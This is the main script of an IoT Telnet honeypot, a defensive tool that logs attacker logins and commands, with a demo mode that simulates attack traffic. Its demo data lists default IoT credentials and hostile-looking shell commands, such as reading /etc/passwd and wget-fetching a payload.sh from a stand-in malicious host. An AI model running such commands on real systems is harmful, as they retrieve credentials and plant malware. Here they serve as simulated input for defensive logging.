#!/usr/bin/env python3
"""
Honeypot CLI — main entry point.

Usage:
    python main.py --start                 Start the live honeypot listener
    python main.py --port 2323             Custom port
    python main.py --demo                  Run a demo with simulated attacks
    python main.py --stats                 Show current attack statistics
"""

import argparse
import random
import time
from colorama import Fore, Style, init

from core import db, telnet_honeypot, geoip

init(autoreset=True)

BANNER = f"""{Fore.CYAN}
 _____     _   _____                       _
|  _  |___| |_|  _  |___ _ _ _____ ___ ___| |_
|     | . |  _|   __|  _| | |     | . |  _| '_|
|__|__|___|_| |__|  |_| |_|_|_|_|_|___|_| |_|_,_|

      IoT Telnet Honeypot - Threat Intel Dashboard
{Style.RESET_ALL}"""

DEMO_USERNAMES = ["admin", "root", "user", "support", "default", "guest"]
DEMO_PASSWORDS = ["admin", "12345", "password", "root", "default", "1234"]
DEMO_COMMANDS = ["ls", "cat /etc/passwd", "wget http://malicious.site/payload.sh",
                  "uname -a", "busybox", "/bin/sh", "cd /tmp", "chmod 777 payload.sh"]
DEMO_IPS = ["185.220.101.7", "45.155.205.233", "103.45.247.12",
            "194.31.98.45", "91.240.118.2", "23.94.55.71"]
DEMO_COUNTRIES = [("Russia", "Moscow"), ("Netherlands", "Amsterdam"),
                   ("China", "Shenzhen"), ("Germany", "Berlin"),
                   ("Brazil", "Sao Paulo"), ("USA", "Ashburn")]


def run_demo():
    print(BANNER)
    print(f"{Fore.GREEN}[*] Running DEMO mode — simulating attacker traffic...{Style.RESET_ALL}\n")
    db.init_db()

    for i in range(8):
        ip = random.choice(DEMO_IPS)
        country, city = random.choice(DEMO_COUNTRIES)
        username = random.choice(DEMO_USERNAMES)
        password = random.choice(DEMO_PASSWORDS)

        print(f"{Fore.RED}[ATTACK]{Style.RESET_ALL} {ip} -> "
              f"user='{username}' pass='{password}' ({country}/{city})")
        db.log_attack(ip, 2323, "telnet", username=username, password=password,
                       country=country, city=city)
        time.sleep(0.4)

        if random.random() > 0.4:
            command = random.choice(DEMO_COMMANDS)
            print(f"{Fore.YELLOW}[COMMAND]{Style.RESET_ALL} {ip} -> {command}")
            db.log_attack(ip, 2323, "telnet", username=username, password=password,
                           command=command, country=country, city=city)
            time.sleep(0.4)

    print(f"\n{Fore.GREEN}[*] Demo complete. {8} simulated sessions logged.{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] Run 'python main.py --stats' to view summary, "
          f"or launch the dashboard with 'streamlit run dashboard/app.py'{Style.RESET_ALL}")


def show_stats():
    db.init_db()
    stats = db.get_stats()

    print(BANNER)
    print(f"{Fore.GREEN}Total attacks logged : {stats['total']}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}Unique attacker IPs   : {stats['unique_ips']}{Style.RESET_ALL}\n")

    print(f"{Fore.YELLOW}Top Attacker IPs:{Style.RESET_ALL}")
    for row in stats["top_ips"]:
        print(f"  {row[0]:<20} {row[1]} attempts")

    print(f"\n{Fore.YELLOW}Top Countries:{Style.RESET_ALL}")
    for row in stats["top_countries"]:
        print(f"  {row[0]:<20} {row[1]} attempts")

    print(f"\n{Fore.YELLOW}Most Tried Credentials:{Style.RESET_ALL}")
    for row in stats["top_creds"]:
        print(f"  {row[0]} / {row[1]:<15} {row[2]} times")


def main():
    parser = argparse.ArgumentParser(description="IoT Telnet Honeypot CLI")
    parser.add_argument("--start", action="store_true", help="Start the live honeypot listener")
    parser.add_argument("--port", type=int, default=2323, help="Port to listen on (default: 2323)")
    parser.add_argument("--demo", action="store_true", help="Run a demo with simulated attack data")
    parser.add_argument("--stats", action="store_true", help="Show attack statistics summary")
    args = parser.parse_args()

    if args.demo:
        run_demo()
    elif args.stats:
        show_stats()
    elif args.start:
        print(BANNER)
        telnet_honeypot.start_listener(port=args.port)
    else:
        print(BANNER)
        parser.print_help()


if __name__ == "__main__":
    main()
